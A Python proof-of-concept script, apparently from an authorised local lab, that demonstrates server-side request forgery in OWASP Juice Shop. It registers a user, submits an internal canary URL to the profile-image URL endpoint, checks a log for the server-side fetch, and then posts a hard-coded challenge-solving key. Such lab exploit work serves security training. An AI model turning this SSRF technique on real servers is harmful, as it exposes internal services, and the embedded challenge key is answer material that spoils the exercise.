#!/usr/bin/env python3
"""Prove SSRF in OWASP Juice Shop through the profile-image URL endpoint.

The PoC runs inside the same internal Docker network as Juice Shop. It
registers a user, logs in, and asks the Juice Shop server to fetch
http://canary:8080/ssrf-proof. The canary is not reachable from the PoC
container's browser; the only way the log line can appear is a server-side
request. That is the proof.

Target: OWASP Juice Shop v20.1.1, endpoint POST /profile/image/url.
This is an authorised local lab. No external target is contacted.
"""
from __future__ import annotations

import http.cookiejar
import json
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
from pathlib import Path

BASE = "http://juice-shop:3000"
CANARY = "http://canary:8080/ssrf-proof"
OFFICIAL_CHALLENGE = (
    "http://localhost:3000/solve/challenges/server-side"
    "?key=tRy_H4rd3r_n0thIng_iS_Imp0ssibl3"
)
LOG = Path("/logs/canary.log")
RESULT = Path("/logs/poc-result.txt")


def request_json(opener, path, payload=None, method=None, token=None):
    headers = {"Accept": "application/json"}
    data = None
    if payload is not None:
        data = json.dumps(payload).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = f"Bearer {token}"
        # The route reads the token from the cookie, not from the Authorization
        # header. urllib's cookie jar normally carries it; setting it
        # explicitly makes the proof independent of cookie-domain handling.
        headers["Cookie"] = f"token={token}"
    req = urllib.request.Request(
        BASE + path, data=data, headers=headers,
        method=method or ("POST" if data is not None else "GET"),
    )
    try:
        with opener.open(req, timeout=10) as resp:
            raw = resp.read()
            try:
                return resp.status, json.loads(raw or b"{}")
            except json.JSONDecodeError:
                return resp.status, {"raw": raw[:200].decode("utf-8", "replace")}
    except urllib.error.HTTPError as exc:
        raw = exc.read()
        return exc.code, {"error": raw[:300].decode("utf-8", "replace")}


def post_form(opener, path, fields, token=None):
    """The profile form posts urlencoded fields, not JSON."""
    headers = {
        "Accept": "text/html,application/json",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    if token:
        headers["Authorization"] = f"Bearer {token}"
        headers["Cookie"] = f"token={token}"
    data = urllib.parse.urlencode(fields).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data, headers=headers, method="POST")
    try:
        with opener.open(req, timeout=10) as resp:
            return resp.status, resp.read()[:200]
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()[:200]


def wait_ready(opener) -> None:
    for _ in range(90):
        try:
            status, _ = request_json(opener, "/rest/admin/application-version")
            if status == 200:
                return
        except (urllib.error.URLError, TimeoutError, ConnectionError):
            pass
        time.sleep(1)
    raise SystemExit("Juice Shop did not become ready within 90 seconds")


def register_and_login(opener) -> str:
    status, questions = request_json(opener, "/api/SecurityQuestions")
    qid = 1
    if status == 200 and isinstance(questions.get("data"), list) and questions["data"]:
        qid = questions["data"][0].get("id", 1)

    email = f"ssrf-{uuid.uuid4().hex[:10]}@example.test"
    password = "SsrfProof!2026"
    status, body = request_json(opener, "/api/Users", {
        "email": email,
        "password": password,
        "passwordRepeat": password,
        "securityQuestion": {"id": qid},
        "securityAnswer": "ssrefuse",
    })
    if status not in (200, 201):
        raise SystemExit(f"registration failed: HTTP {status} {body}")

    status, body = request_json(opener, "/rest/user/login", {
        "email": email, "password": password,
    })
    token = ((body.get("authentication") or {}).get("token") or "")
    if status != 200 or not token:
        raise SystemExit(f"login failed: HTTP {status} {body}")
    return token


def wait_for_canary(timeout: float = 15.0) -> str | None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if LOG.exists():
            for line in LOG.read_text(encoding="utf-8").splitlines():
                if "/ssrf-proof" in line:
                    return line
        time.sleep(0.5)
    return None


def main() -> int:
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    wait_ready(opener)
    token = register_and_login(opener)

    LOG.parent.mkdir(parents=True, exist_ok=True)
    LOG.write_text("", encoding="utf-8")

    status, body = post_form(
        opener, "/profile/image/url", {"imageUrl": CANARY}, token=token)
    print(f"profile/image/url -> HTTP {status}")

    line = wait_for_canary()
    if line is None:
        print("SSRF NOT CONFIRMED: the canary saw no request")
        RESULT.write_text("SSRF NOT CONFIRMED\n", encoding="utf-8")
        return 1

    proof = (
        "SSRF CONFIRMED\n"
        f"target=OWASP Juice Shop v20.1.1\n"
        f"endpoint=POST /profile/image/url\n"
        f"payload={CANARY}\n"
        f"canary={line}\n"
    )
    print(proof)
    RESULT.write_text(proof, encoding="utf-8")

    # The official challenge URL is a self-targeted request. It is attempted
    # after the independent canary proof; failure here does not invalidate the
    # SSRF finding because the challenge has an extra prerequisite.
    status, _ = post_form(
        opener, "/profile/image/url", {"imageUrl": OFFICIAL_CHALLENGE}, token=token)
    print(f"official challenge URL -> HTTP {status} (self-targeted, extra prereqs may apply)")
    return 0


if __name__ == "__main__":
    sys.exit(main())
